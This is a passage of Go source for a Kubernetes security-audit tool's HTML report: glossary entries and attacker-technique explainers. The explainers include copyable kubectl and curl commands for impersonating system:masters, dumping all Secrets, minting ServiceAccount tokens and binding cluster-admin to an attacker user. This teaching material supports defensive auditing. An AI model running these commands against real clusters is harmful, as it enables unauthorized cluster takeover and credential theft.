// Package report — glossary and explainer copy used by the interactive attack-graph in the HTML
// report. This is presentation-layer content: it deliberately does not live on models.Finding so
// it stays out of JSON/CSV/SARIF outputs, and lets us iterate on copy without re-running scans.
//
// All HTML strings are rendered into a self-contained report — no remote assets, no <script>
// content, only inline markup for typography (<code>, <strong>, <em>, <p>).
package report

import (
	"html/template"
	"strings"

	"github.com/0hardik1/kubesplaining/internal/models"
)

// GlossaryEntry teaches one Kubernetes concept that appears as an entry-point or capability node
// in the attack graph. Short feeds tooltips; Long renders into the side-panel detail view.
type GlossaryEntry struct {
	Title  string        `json:"Title"`
	Short  string        `json:"Short"`
	Long   template.HTML `json:"Long"`
	DocURL string        `json:"DocURL,omitempty"`
}

// AttackerStep is one entry in an attacker walkthrough. Note is plain-language description
// (always shown). Cmd, when set, is the literal shell command — only Cmd lands in the
// copyable code block, so a reader who clicks Copy gets a runnable string, not prose.
type AttackerStep struct {
	Note string `json:"Note,omitempty"`
	Cmd  string `json:"Cmd,omitempty"`
}

// TechniqueExplainer describes one attacker technique in plain language. Plain renders as HTML
// in the side-panel; AttackerSteps is rendered as an ordered list ("here is what an attacker
// would actually run, in order").
type TechniqueExplainer struct {
	Title         string         `json:"Title"`
	Plain         template.HTML  `json:"Plain"`
	Mitre         string         `json:"Mitre,omitempty"`
	AttackerSteps []AttackerStep `json:"AttackerSteps,omitempty"`
}

// CategoryExplainer is the impact-lane copy. Plain explains what the category means in
// concrete terms; Examples lists real-world manifestations a reader can picture.
type CategoryExplainer struct {
	Title    string        `json:"Title"`
	Plain    template.HTML `json:"Plain"`
	Examples []string      `json:"Examples,omitempty"`
}

// Glossary maps a stable key (subject Kind, resource Kind, or k8s concept name) to its
// teaching entry. Keys must match the GlossaryKey set on GraphNodeDetail at build time.
var Glossary = map[string]GlossaryEntry{
	"ServiceAccount": {
		Title:  "ServiceAccount",
		Short:  "An identity used by pods (not humans) to call the Kubernetes API.",
		Long:   template.HTML(`<p>A <strong>ServiceAccount</strong> is an in-cluster identity assigned to pods. Every pod gets a token mounted at <code>/var/run/secrets/kubernetes.io/serviceaccount/token</code>, and that token <em>is</em> the credential. If an attacker reads that file from inside a compromised container (or creates a pod that mounts the token), they can call the API <em>as</em> the ServiceAccount, with whatever permissions the SA has been granted.</p><p>This is the most common pivot in real-world Kubernetes attacks: compromise one pod, steal its token, ride the token to wherever its RBAC allows.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/security/service-accounts/",
	},
	"Group": {
		Title:  "Group",
		Short:  "A label attached to authenticated identities (for example, system:masters acts as cluster-admin).",
		Long:   template.HTML(`<p>A <strong>Group</strong> is a string label associated with users or ServiceAccounts at authentication time. RoleBindings can target groups, so <em>everyone</em> in the group inherits the bound permissions. Two groups deserve special care:</p><ul><li><code>system:masters</code>: hardcoded as cluster-admin. Membership is permanent (you cannot un-grant it via RBAC).</li><li><code>system:authenticated</code>: every authenticated identity. Bind anything sensitive to this and you grant it to the world.</li></ul><p>Groups are assigned by the authenticator (OIDC claims, certificate organization fields, etc.), not stored in the API server, which means they don't appear in <code>kubectl get</code>.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/rbac/#default-roles-and-role-bindings",
	},
	"User": {
		Title:  "User",
		Short:  "A human (or external automation) authenticated by certs, OIDC, or static tokens.",
		Long:   template.HTML(`<p>A <strong>User</strong> in Kubernetes is whoever the authenticator says they are. There is no User object in the API. Identity comes from a client certificate's CN, an OIDC <code>sub</code> claim, a webhook, or a static token. RBAC then targets that identity by name. If you see "User foo" in a finding, foo is whatever string the authentication layer produced.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/authentication/",
	},
	"Pod": {
		Title:  "Pod",
		Short:  "The smallest schedulable unit: one or more containers sharing a network and storage namespace.",
		Long:   template.HTML(`<p>A <strong>Pod</strong> wraps one or more containers that share an IP, hostname, and volumes. From an attacker's perspective, a pod is a foothold: the API token mounted into it grants the pod's ServiceAccount permissions; if the pod is privileged or mounts the host filesystem, it's also a path to escape onto the node.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/workloads/pods/",
	},
	"Deployment": {
		Title:  "Deployment",
		Short:  "A controller that keeps N copies of a pod running, with rolling updates.",
		Long:   template.HTML(`<p>A <strong>Deployment</strong> manages a ReplicaSet which manages Pods. The dangerous attribute lives on the pod template: every replica inherits the same ServiceAccount, the same securityContext, and the same volume mounts. A risky pod template multiplies into N risky pods.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/workloads/controllers/deployment/",
	},
	"DaemonSet": {
		Title: "DaemonSet",
		Short: "Runs a copy of a pod on every node (often privileged: log collectors, CNI agents).",
		Long:  template.HTML(`<p>A <strong>DaemonSet</strong> schedules one pod per node, typically for cluster infrastructure (CNI, log shipping, node monitoring). DaemonSets are frequent targets because they often need <code>hostNetwork</code>, <code>hostPath</code>, or <code>privileged</code> to do their job, which makes them ideal for attackers if compromised.</p>`),
	},
	"StatefulSet": {
		Title: "StatefulSet",
		Short: "Pods with stable identities and persistent storage: databases, queues.",
		Long:  template.HTML(`<p>A <strong>StatefulSet</strong> gives each pod a stable DNS name and dedicated PersistentVolume. Compromise here often means access to durable application data: databases, message queues, caches.</p>`),
	},
	"ReplicaSet": {
		Title: "ReplicaSet",
		Short: "Maintains a stable set of pod replicas. Usually managed by a Deployment.",
		Long:  template.HTML(`<p>A <strong>ReplicaSet</strong> keeps a target number of identical pods running. You normally don't manage these directly; a Deployment owns them.</p>`),
	},
	"Job": {
		Title: "Job",
		Short: "Runs a pod (or pods) to completion: batch tasks, migrations.",
		Long:  template.HTML(`<p>A <strong>Job</strong> executes one or more pods that must complete successfully. Jobs are a common attacker mechanism for one-shot privilege use ("create a Job that mounts the host filesystem, do the thing, exit").</p>`),
	},
	"Secret": {
		Title:  "Secret",
		Short:  "Stores credentials: TLS keys, registry creds, API tokens, ServiceAccount tokens.",
		Long:   template.HTML(`<p>A <strong>Secret</strong> holds sensitive data: registry pull credentials, TLS private keys, ServiceAccount tokens. Secrets are base64-encoded, <em>not</em> encrypted by default. Anyone with <code>get</code> on the Secret resource can read the contents in cleartext. <code>get</code>/<code>list</code>/<code>watch</code> on Secrets in <code>kube-system</code> is effectively cluster-admin: that namespace holds the controller-manager and kube-scheduler tokens.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/configuration/secret/",
	},
	"ConfigMap": {
		Title: "ConfigMap",
		Short: "Non-sensitive key/value config data injected into pods. Often misused for credentials.",
		Long:  template.HTML(`<p>A <strong>ConfigMap</strong> stores plain-text configuration that pods read at startup. They are <em>not</em> meant to hold secrets, but in practice teams put database URLs (with passwords), API keys, and tokens in ConfigMaps. Kubesplaining flags credential-shaped keys for that reason.</p>`),
	},
	"AccessEntry": {
		Title: "EKS access entry",
		Short: "An EKS control-plane record that maps an AWS IAM principal to Kubernetes groups and access policies.",
		Long:  template.HTML(`<p>An <strong>EKS access entry</strong> is how a modern EKS cluster decides which AWS IAM roles and users may talk to the Kubernetes API, and as whom. It replaces the older <code>aws-auth</code> ConfigMap. Each entry names one IAM principal, an optional list of Kubernetes groups, and zero or more AWS-managed <em>access policies</em> (for example <code>AmazonEKSClusterAdminPolicy</code>) applied at cluster or namespace scope.</p><p>Access entries are not Kubernetes objects. They live in the EKS API, so an in-cluster RBAC audit cannot see them; kubesplaining reads them from an export made with <code>scripts/eks-access-entries.sh</code>.</p>`),
	},
	"ClusterRole": {
		Title:  "ClusterRole",
		Short:  "A cluster-wide bag of (verbs × resources) permissions, granted via a binding.",
		Long:   template.HTML(`<p>A <strong>ClusterRole</strong> is a named set of permissions ("can <code>get</code>/<code>list</code> on <code>pods</code> across the cluster"). It does nothing on its own; it must be granted to a subject through a ClusterRoleBinding (cluster-wide) or RoleBinding (one namespace).</p><p>The infamous <code>cluster-admin</code> ClusterRole grants <code>verbs: ["*"]</code> on <code>resources: ["*"]</code> in <code>apiGroups: ["*"]</code>, which is total control.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/rbac/",
	},
	"ClusterRoleBinding": {
		Title:  "ClusterRoleBinding",
		Short:  "Grants a ClusterRole's permissions to a subject across the entire cluster.",
		Long:   template.HTML(`<p>A <strong>ClusterRoleBinding</strong> assigns a ClusterRole to subjects (Users, Groups, ServiceAccounts) at cluster scope, not just one namespace. A binding to <code>cluster-admin</code> here means the subject can do anything anywhere. Always look at <em>both</em> what role is bound <em>and</em> who it is bound to.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/rbac/",
	},
	"Role": {
		Title: "Role",
		Short: "Like a ClusterRole, but scoped to a single namespace.",
		Long:  template.HTML(`<p>A <strong>Role</strong> is a permission set that only applies inside one namespace. Roles cannot reference cluster-scoped resources (like Nodes or PersistentVolumes).</p>`),
	},
	"RoleBinding": {
		Title: "RoleBinding",
		Short: "Grants a Role (or ClusterRole) to a subject, scoped to one namespace.",
		Long:  template.HTML(`<p>A <strong>RoleBinding</strong> assigns permissions inside a single namespace. It can reference a Role from the same namespace or a ClusterRole. When it references a ClusterRole, the permissions still only apply inside the binding's namespace.</p>`),
	},
	"Namespace": {
		Title: "Namespace",
		Short: "A logical partition for resources: most policies, quotas, and RBAC scope to one.",
		Long:  template.HTML(`<p>A <strong>Namespace</strong> divides cluster resources by team, environment, or application. RoleBindings, NetworkPolicies, ResourceQuotas, and most admission rules apply at namespace scope. Compromising one workload in a namespace often gives lateral access to the rest of that namespace's resources.</p>`),
	},
	"hostPath": {
		Title:  "hostPath volume",
		Short:  "Mounts a directory from the underlying node into the pod (a classic container-escape vector).",
		Long:   template.HTML(`<p>A <strong>hostPath</strong> volume bind-mounts a path from the host node into the container. Sensitive paths like <code>/</code>, <code>/etc</code>, <code>/var/run/docker.sock</code>, or <code>/var/lib/kubelet</code> turn the pod into a node-takeover primitive: an attacker inside the pod can write systemd units, read the kubelet's credentials, or directly invoke the container runtime to start privileged containers on the host.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/storage/volumes/#hostpath",
	},
	"PersistentVolume": {
		Title:  "PersistentVolume",
		Short:  "A cluster-scoped storage handle. PVs that wrap hostPath bypass Pod Security Admission.",
		Long:   template.HTML(`<p>A <strong>PersistentVolume</strong> is a cluster-scoped storage object that a PersistentVolumeClaim binds to. PVs come from many sources: CSI drivers, NFS, iSCSI, and (dangerously) <code>hostPath</code>. The Pod Security Admission controller inspects the PodSpec only and never follows the PVC -> PV indirection, so a PV that wraps a sensitive hostPath (<code>/</code>, <code>/etc</code>, <code>/var/lib/kubelet</code>, the container runtime sockets) becomes an unobservable node-escape primitive: a Pod in a Baseline- or Restricted-enforced namespace can mount the equivalent of a sensitive hostPath simply by claiming the PV.</p><p>PVs are non-namespaced. Whoever can create or modify PVs can therefore expose sensitive node directories to any tenant in the cluster, regardless of namespace boundaries.</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/storage/persistent-volumes/",
	},
	"PrivilegedContainer": {
		Title:  "Privileged container",
		Short:  "Runs with kernel-level access to the host (equivalent to root on the node).",
		Long:   template.HTML(`<p>Setting <code>securityContext.privileged: true</code> disables most container isolation: the container gets every Linux capability, can access all host devices, and can mount host filesystems. From a privileged container an attacker can escape to the node trivially (<code>nsenter</code>, mount the host's <code>/</code>, write a SUID binary, etc.).</p>`),
		DocURL: "https://kubernetes.io/docs/concepts/security/pod-security-standards/",
	},
	"hostNetwork": {
		Title: "hostNetwork",
		Short: "Pod shares the node's network namespace, so it sees and binds host ports.",
		Long:  template.HTML(`<p>With <code>hostNetwork: true</code>, the pod sees the host's network interfaces directly. It can reach the kubelet on <code>localhost:10250</code>, sniff or spoof traffic between other workloads on that node, and bind privileged ports without going through the CNI.</p>`),
	},
	"hostPID": {
		Title: "hostPID",
		Short: "Pod sees and can signal every process on the node, including the kubelet.",
		Long:  template.HTML(`<p>With <code>hostPID: true</code>, the pod's PID namespace is the host's. It can <code>ps</code> all processes (including the kubelet), read <code>/proc/&lt;pid&gt;/environ</code> for credentials, and join other processes' namespaces with <code>nsenter</code>.</p>`),
	},
	"RunAsRoot": {
		Title: "Container runs as root (UID 0)",
		Short: "No runAsNonRoot constraint, so kernel exploits and breakout primitives apply.",
		Long:  template.HTML(`<p>Containers that run as UID 0 are not automatically dangerous, but they remove a layer of defence. Combined with capabilities or hostPath, root-in-container becomes root-on-node much more easily.</p>`),
	},
	"Capabilities": {
		Title: "Linux capabilities",
		Short: "Fine-grained kernel privileges: SYS_ADMIN, NET_ADMIN, and similar are container-escape primitives.",
		Long:  template.HTML(`<p>Linux <strong>capabilities</strong> split root's powers into ~40 buckets. <code>SYS_ADMIN</code> alone is enough to mount filesystems and break out of most container runtimes. <code>NET_ADMIN</code> allows traffic redirection. <code>SYS_PTRACE</code> lets a container read other processes' memory. The principle is: drop everything, add only what is needed.</p>`),
	},
	"NetworkPolicy": {
		Title: "NetworkPolicy",
		Short: "Cluster-internal firewall. Without one, every pod can talk to every other pod.",
		Long:  template.HTML(`<p>A <strong>NetworkPolicy</strong> restricts which pods can talk to which. The default in Kubernetes is <em>allow-all</em>: a pod with no NetworkPolicies covering it can reach every pod in the cluster, including the API server, etcd via metrics endpoints, and internal services. Lateral movement after pod compromise depends on whether NetworkPolicies are enforced.</p>`),
	},
	"AdmissionWebhook": {
		Title: "Admission webhook",
		Short: "A pluggable validator/mutator for API requests; failurePolicy: Ignore is a security gap.",
		Long:  template.HTML(`<p>An <strong>admission webhook</strong> intercepts API requests before they are persisted, allowing custom policy. If a security-critical webhook has <code>failurePolicy: Ignore</code>, an outage of the webhook backend silently disables enforcement, and attackers can race a webhook restart and slip through.</p>`),
	},
	"MutatingAdmissionPolicy": {
		Title:  "MutatingAdmissionPolicy",
		Short:  "In-tree, webhookless CEL/JSONPatch mutator; write access to it and its binding rewrites every admitted object.",
		Long:   template.HTML(`<p>A <strong>MutatingAdmissionPolicy</strong> rewrites objects as the API server admits them, using CEL, a JSON patch, or an ApplyConfiguration stored in etcd and executed in-process (GA in Kubernetes v1.36). It is the mutating counterpart of the <code>ValidatingAdmissionPolicy</code> and the webhookless replacement for a mutating admission webhook: there is no external endpoint, serving certificate, or backing Deployment.</p><p>A policy only runs once a <code>MutatingAdmissionPolicyBinding</code> activates it, so the two objects are a pair. Whoever can <code>create</code>/<code>update</code>/<code>patch</code> both can inject <code>privileged: true</code>, a <code>hostPath</code>, or a sidecar into every future pod. Because mutating admission runs before validating admission, the injected pod still faces Pod Security Admission and must land in a namespace PSA does not restrict, which is why write access here is treated like write access to <code>ClusterRoleBindings</code>.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/mutating-admission-policy/",
	},
	"kube-system": {
		Title: "kube-system namespace",
		Short: "Holds the control plane's ServiceAccounts and tokens. Read-access here is cluster-admin.",
		Long:  template.HTML(`<p>The <strong>kube-system</strong> namespace contains tokens for the controller-manager, kube-scheduler, and other privileged controllers. Anyone who can <code>get</code>/<code>list</code>/<code>watch</code> Secrets in kube-system can read those tokens and act as those controllers, which is effectively cluster-admin.</p>`),
	},
	"system:masters": {
		Title: "system:masters group",
		Short: "Hardcoded as cluster-admin. Membership cannot be revoked through RBAC.",
		Long:  template.HTML(`<p>The <strong>system:masters</strong> group is special-cased in the API server: members bypass RBAC and act as cluster-admin. The membership comes from the authenticator (typically certificate <code>O=system:masters</code>) and <em>cannot</em> be removed by deleting bindings; it is wired in below the RBAC layer.</p>`),
	},
	"ResourceQuota": {
		Title: "ResourceQuota",
		Short: "Namespace-scoped cap on CPU, memory, and object counts (prevents noisy-neighbor and DoS).",
		Long:  template.HTML(`<p>A <strong>ResourceQuota</strong> caps total compute and object counts inside a namespace: aggregate CPU / memory requests and limits across all pods, plus per-kind object counts (Pods, Services, Secrets, PVCs). Once a quota exists, the kube-apiserver rejects any pod whose containers do not declare matching <code>resources.requests</code> and <code>resources.limits</code> for the quota's tracked resources. ResourceQuota is the namespace-level multi-tenancy backstop: without it, a single workload can starve every co-tenant on the same node, or an attacker who lands code execution can spawn unlimited replicas / Secrets / Pods until something breaks.</p>`),
	},
	"LivenessProbe": {
		Title: "Liveness probe",
		Short: "Periodic kubelet check that restarts a container when it stops responding.",
		Long:  template.HTML(`<p>A <strong>livenessProbe</strong> is a periodic HTTP / TCP / exec / gRPC check the kubelet runs against the container. When it fails for <code>failureThreshold</code> consecutive intervals, the kubelet kills and restarts the container. Liveness solves the "PID 1 is alive but wedged" case: a deadlocked thread, an infinite GC loop, or a stuck-on-startup dependency. It is intentionally <em>different</em> from the <code>readinessProbe</code> (which gates Service endpoint membership, not restart). The correct shape is a tiny <code>/livez</code> handler with no downstream dependencies; a liveness probe that touches the database will restart the pod every time the database hiccups, amplifying outages.</p>`),
	},
	"LimitRange": {
		Title: "LimitRange",
		Short: "Namespace-scoped default + min/max for pod / container resource requests and limits.",
		Long:  template.HTML(`<p>A <strong>LimitRange</strong> declares per-namespace default <code>requests</code> / <code>limits</code> for pod and container resources, plus optional <code>min</code> / <code>max</code> bounds the kube-apiserver enforces at admission. When a pod is created without explicit resources, the LimitRange default is injected, so authors who forget the limits no longer ship <code>BestEffort</code> workloads by accident. Combined with a namespace <code>ResourceQuota</code> the pair gives operators a default-on baseline (LimitRange) plus a hard cap (ResourceQuota), which together prevent both noisy-neighbor failures and unbounded resource consumption from a single misconfiguration.</p>`),
	},
	"CertificateSigningRequest": {
		Title:  "CertificateSigningRequest",
		Short:  "API resource for requesting a signed client / serving certificate from the cluster CA.",
		Long:   template.HTML(`<p>A <strong>CertificateSigningRequest</strong> (CSR) carries an x509 signing request that asks the cluster's CA to issue a certificate. The signer is named via <code>spec.signerName</code> (e.g. <code>kubernetes.io/kube-apiserver-client</code> for API authentication, <code>kubernetes.io/kubelet-serving</code> for node serving certs). The CSR's Subject DN is chosen by whoever submits it: the <code>CN</code> becomes the authenticated User and each <code>O</code> (Organization) becomes a Group. The apiserver applies that mapping to <em>any</em> certificate signed by a CA in its <code>--client-ca-file</code> — it never asks whether the identity in the certificate is one Kubernetes would have issued. Kubernetes never issues a certificate to a ServiceAccount, yet a cert with <code>CN=system:serviceaccount:kube-system:&lt;sa&gt;</code> authenticates as exactly that ServiceAccount and inherits its bindings.</p><p>Four RBAC grants control the lifecycle, in two pairs. <em>Approving</em> needs <code>update</code>/<code>patch</code> on <code>certificatesigningrequests/approval</code> <em>and</em> the <code>approve</code> verb on the CSR's <code>signers</code> resource (enforced by the CertificateApproval admission plugin since 1.19); the kube-controller-manager then signs whatever was approved. <em>Signing</em> needs the <code>sign</code> verb on <code>signers</code> plus <code>update</code> on <code>certificatesigningrequests/status</code>, which is how a signer writes the issued certificate back. Whoever holds a full pair is effectively a cluster admin.</p><p>One nuance decides whether a given attempt works: the CertificateSubjectRestriction admission plugin (default-on since 1.19) rejects <code>kubernetes.io/kube-apiserver-client</code> CSRs that name <code>system:masters</code> as an Organization, so the textbook attack fails on modern clusters — but nothing restricts the Common Name, so claiming a privileged ServiceAccount or control-plane user still works. Cert lifetime is whatever the signer applies (often a year), Kubernetes publishes no CRL or OCSP, and revoking the RBAC grant does not invalidate an already-issued cert: only a CA rotation does.</p>`),
		DocURL: "https://kubernetes.io/docs/reference/access-authn-authz/certificate-signing-requests/",
	},
	// Cloud-provider entries (EKS / AWS). Surface IAM concepts that show up as
	// external Subjects on KUBE-CLOUD-* findings and as external nodes in the
	// privesc graph, so a reader following an IRSA or aws-auth chain has the
	// background to read the side panel without context-switching to AWS docs.
	"AWSAccount": {
		Title:  "AWS Account",
		Short:  "Top-level container for AWS resources and IAM identities.",
		Long:   template.HTML(`<p>An <strong>AWS account</strong> is the billing and isolation boundary that owns every IAM role, IAM user, and AWS resource an EKS cluster touches. Cross-account access requires explicit trust-policy statements, so the account number in an ARN is the first thing to check when an IAM principal shows up in an aws-auth mapping or IRSA annotation.</p>`),
		DocURL: "https://docs.aws.amazon.com/general/latest/gr/accts.html",
	},
	"IAMRole": {
		Title:  "AWS IAM Role",
		Short:  "AWS identity that pods can assume via IRSA.",
		Long:   template.HTML(`<p>An <strong>AWS IAM role</strong> is an assumable identity in an AWS account: it carries a permissions policy plus a trust policy that names who may assume it. On EKS, the trust policy can name the cluster's OIDC issuer, so a Kubernetes ServiceAccount with the matching <code>eks.amazonaws.com/role-arn</code> annotation can call <code>sts:AssumeRoleWithWebIdentity</code> and receive short-lived AWS credentials.</p><p>Because the role's permissions apply to whatever workload mounts the SA, an over-broad IAM role (e.g. one with <code>AdministratorAccess</code>) becomes an AWS-side privilege escalation primitive routed through Kubernetes.</p>`),
		DocURL: "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles.html",
	},
	"IAMUser": {
		Title:  "AWS IAM User",
		Short:  "AWS human / programmatic identity, often mapped via aws-auth.",
		Long:   template.HTML(`<p>An <strong>AWS IAM user</strong> is a long-lived identity, typically representing a human or a CI system, that authenticates with an access-key pair. On EKS, the <code>aws-auth</code> ConfigMap can map an IAM user ARN to one or more Kubernetes groups: if those groups include <code>system:masters</code>, or if any of them is bound to <code>cluster-admin</code>, that AWS user is effectively cluster-admin without ever appearing in <code>kubectl get clusterrolebindings</code>.</p>`),
		DocURL: "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_users.html",
	},
	"IMDSEndpoint": {
		Title:  "EC2 Instance Metadata Service",
		Short:  "Link-local credential endpoint (169.254.169.254); reachable by default from EC2-backed pods.",
		Long:   template.HTML(`<p>The <strong>EC2 Instance Metadata Service</strong> (IMDS) is a link-local HTTP service at <code>169.254.169.254</code> that returns the EC2 instance's attached IAM role credentials, among other metadata. On an EKS worker node, that role is typically the node IAM role with permissions like <code>ec2:DescribeInstances</code> and <code>ecr:GetAuthorizationToken</code>, plus whatever the operator added.</p><p>Pods inherit the host's network unless a NetworkPolicy blocks egress to <code>169.254.169.254/32</code>: a compromised pod can curl IMDS, steal node-role credentials, and pivot into AWS. IMDSv2 (token-based) mitigates SSRF but does not block in-cluster pod access.</p>`),
		DocURL: "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html",
	},
	"IRSA": {
		Title:  "IAM Roles for Service Accounts",
		Short:  "EKS mechanism that lets a Kubernetes SA assume an AWS IAM role via STS.",
		Long:   template.HTML(`<p><strong>IAM Roles for Service Accounts</strong> (IRSA) is the EKS-native way to give a Kubernetes ServiceAccount AWS permissions without putting long-lived credentials into a Secret. The SA is annotated with <code>eks.amazonaws.com/role-arn=arn:aws:iam::&lt;acct&gt;:role/&lt;role&gt;</code>, the cluster's OIDC provider signs the projected SA token, and the AWS SDK calls <code>sts:AssumeRoleWithWebIdentity</code> to exchange the token for time-bounded AWS credentials.</p><p>IRSA is the preferred alternative to mounting node-role credentials via IMDS, because it scopes AWS access per-workload. The risk is the same as any RBAC grant: an over-broad IAM role attached to a low-trust SA is an AWS privilege-escalation primitive.</p>`),
		DocURL: "https://docs.aws.amazon.com/eks/latest/userguide/iam-roles-for-service-accounts.html",
	},
}

// Techniques maps a privesc-action key (matching the Action strings in
// internal/analyzer/privesc/graph.go) to its educational content.
var Techniques = map[string]TechniqueExplainer{
	"impersonate_system_masters": {
		Title: "Impersonation of system:masters",
		Plain: template.HTML(`<p>The <code>impersonate</code> verb on <code>groups</code> with no <code>resourceNames</code> (or with <code>resourceNames</code> that list <code>system:masters</code>) lets the holder send requests as the hard-coded <code>system:masters</code> group. The kube-apiserver short-circuits authorization for that group, so every API call succeeds regardless of RBAC.</p><p>This is the worst-case impersonation grant: it bypasses the cluster's entire RBAC layer rather than borrowing another principal's permissions.</p>`),
		Mitre: "T1078.004 — Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the bypass works by querying as system:masters", Cmd: "kubectl auth can-i --list --as=system:masters --as-group=system:masters"},
			{Note: "Read every Secret cluster-wide", Cmd: "kubectl --as=system:masters --as-group=system:masters get secrets -A"},
		},
	},
	"mint_arbitrary_token": {
		Title: "Mint a token for any ServiceAccount",
		Plain: template.HTML(`<p>The <code>create</code> verb on <code>serviceaccounts/token</code> at cluster scope (without <code>resourceNames</code>) lets the holder mint a fresh, valid token for <em>any</em> ServiceAccount in any namespace. No pod creation or exec needed, and it leaves a thinner audit trail than the pod-mount route.</p>`),
		Mitre: "T1528 — Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "Mint a 24h token for a privileged ServiceAccount", Cmd: "kubectl create token <sa> -n <ns> --duration=24h"},
			{Note: "Call the API as the ServiceAccount using the minted token", Cmd: "curl --header 'Authorization: Bearer <token>' https://kubernetes.default.svc/api/..."},
		},
	},
	"impersonate": {
		Title: "RBAC impersonation",
		Plain: template.HTML(`<p>Kubernetes has a built-in "act as another user" feature: the <code>impersonate</code> verb on <code>users</code>, <code>groups</code>, or <code>serviceaccounts</code>. Anyone with that verb can submit requests as <em>any</em> identity, bypassing whatever permissions they don't have themselves.</p><p>Granting <code>impersonate</code> on <code>groups</code> with no <code>resourceNames</code> is equivalent to cluster-admin: the holder can impersonate <code>system:masters</code>. A <code>resourceNames</code> list limits the grant to the names it lists, compared exactly: <code>resourceNames: ["*"]</code> names a group literally called <code>*</code>, not every group.</p>`),
		Mitre: "T1078.004 — Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm impersonation works", Cmd: "kubectl auth can-i --list --as=system:masters"},
			{Note: "Exfiltrate every secret", Cmd: "kubectl --as=system:masters get secrets -A"},
			{Note: "Pin permanent cluster-admin for an attacker-controlled user", Cmd: "kubectl --as=system:masters create clusterrolebinding pwn --clusterrole=cluster-admin --user=attacker"},
		},
	},
	"impersonate_serviceaccount": {
		Title: "Scoped ServiceAccount impersonation",
		Plain: template.HTML(`<p>The <code>impersonate</code> verb on <code>serviceaccounts</code>, when it is bounded, lets the holder act as a specific set of ServiceAccounts. Two bounds produce this edge. A namespace-scoped <strong>RoleBinding</strong> reaches only the ServiceAccounts in the binding's namespace. A <code>resourceNames</code> list reaches only the ServiceAccounts with those names; on a ClusterRoleBinding the names apply in every namespace, because the apiserver checks <code>Impersonate-User: system:serviceaccount:&lt;ns&gt;:&lt;name&gt;</code> as <code>impersonate serviceaccounts</code> on <code>&lt;name&gt;</code> in <code>&lt;ns&gt;</code>. Either way it is a token-free credential-borrow that inherits whatever permissions the impersonated SA happens to have.</p><p>Real exposure depends on what the reachable SAs can do: one bound to a powerful ClusterRole becomes a stepping stone out of the namespace.</p>`),
		Mitre: "T1078.004 — Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "List the SAs you can impersonate (every SA in the binding's namespace)", Cmd: "kubectl get sa -n <ns>"},
			{Note: "Borrow a target SA's identity and probe its reach", Cmd: "kubectl auth can-i --list --as=system:serviceaccount:<ns>:<target-sa>"},
			{Note: "Read whatever the impersonated SA can read (Secrets, ConfigMaps, etc.)", Cmd: "kubectl --as=system:serviceaccount:<ns>:<target-sa> get secrets -A"},
		},
	},
	"impersonate_group": {
		Title: "Group impersonation (scoped)",
		Plain: template.HTML(`<p>The <code>impersonate</code> verb on <code>groups</code>, scoped with <code>resourceNames</code> to groups other than <code>system:masters</code>. The apiserver checks every <code>Impersonate-Group</code> value on its own, as <code>impersonate groups</code> on that group name, so this grant reaches only the groups it lists. It is not a cluster-admin grant: the holder gains exactly what the bindings that name the group grant.</p><p>That is why this edge points at a specific Group, and only at a group that some binding names. The chain continues only if that group's bindings lead somewhere. The apiserver also refuses <code>Impersonate-Group</code> without an <code>Impersonate-User</code> on the same request, and authorizes that user separately.</p>`),
		Mitre: "T1078.004: Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "List the groups the grant names (the resourceNames on its groups rule)", Cmd: "kubectl get clusterrole <role> -o yaml"},
			{Note: "Check what the named group can do", Cmd: "kubectl auth can-i --list --as=<user> --as-group=<group>"},
			{Note: "Act with the group's grants", Cmd: "kubectl --as=<user> --as-group=<group> get secrets -A"},
		},
	},
	"impersonate_user": {
		Title: "User impersonation",
		Plain: template.HTML(`<p>The <code>impersonate</code> verb on <code>users</code> lets the holder send API requests as a named human or client-certificate identity. Unlike group impersonation it is not a cluster-admin grant by itself: there is no hard-coded privileged username the way <code>system:masters</code> is a hard-coded privileged group, so the verb is worth exactly what the users it can reach are worth.</p><p>That is why this edge points at a specific User rather than straight at a sink. The chain continues only if that user's own bindings lead somewhere. Many clusters hold no privileged User subject at all: on kubeadm the admin identity carries the group <code>kubeadm:cluster-admins</code>, not a privileged username.</p><p>Impersonating a ServiceAccount needs a different grant. An <code>Impersonate-User</code> header carrying the <code>system:serviceaccount:</code> prefix is authorized against <code>serviceaccounts</code>, not <code>users</code>.</p>`),
		Mitre: "T1078.004 — Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Enumerate which users any binding names", Cmd: "kubectl get clusterrolebindings,rolebindings -A -o json | jq -r '.items[].subjects[]? | select(.kind==\"User\") | .name' | sort -u"},
			{Note: "Check what the impersonated user can actually do", Cmd: "kubectl auth can-i --list --as=<user>"},
			{Note: "Act as them", Cmd: "kubectl --as=<user> get secrets -A"},
		},
	},
	"mutating_policy_inject": {
		Title: "MutatingAdmissionPolicy injection",
		Plain: template.HTML(`<p>A <strong>MutatingAdmissionPolicy</strong> is the in-tree, webhookless way to rewrite objects as the API server admits them (GA in Kubernetes v1.36). Its CEL / JSONPatch mutation lives in etcd and runs inside the API server, so unlike a mutating webhook there is no external endpoint, TLS certificate, or backing Deployment to notice.</p><p>An attacker who can write both the policy and a binding for it injects <code>privileged: true</code>, a <code>hostPath</code> mount, or an extra container into every pod created afterwards. Mutating admission runs <em>before</em> validating admission, so the injected pod still faces Pod Security Admission: the mutation targets a namespace PSA does not restrict (an unlabeled one, or <code>kube-system</code>), lands a privileged pod there, and that is a node escape.</p>`),
		Mitre: "T1610 — Deploy Container",
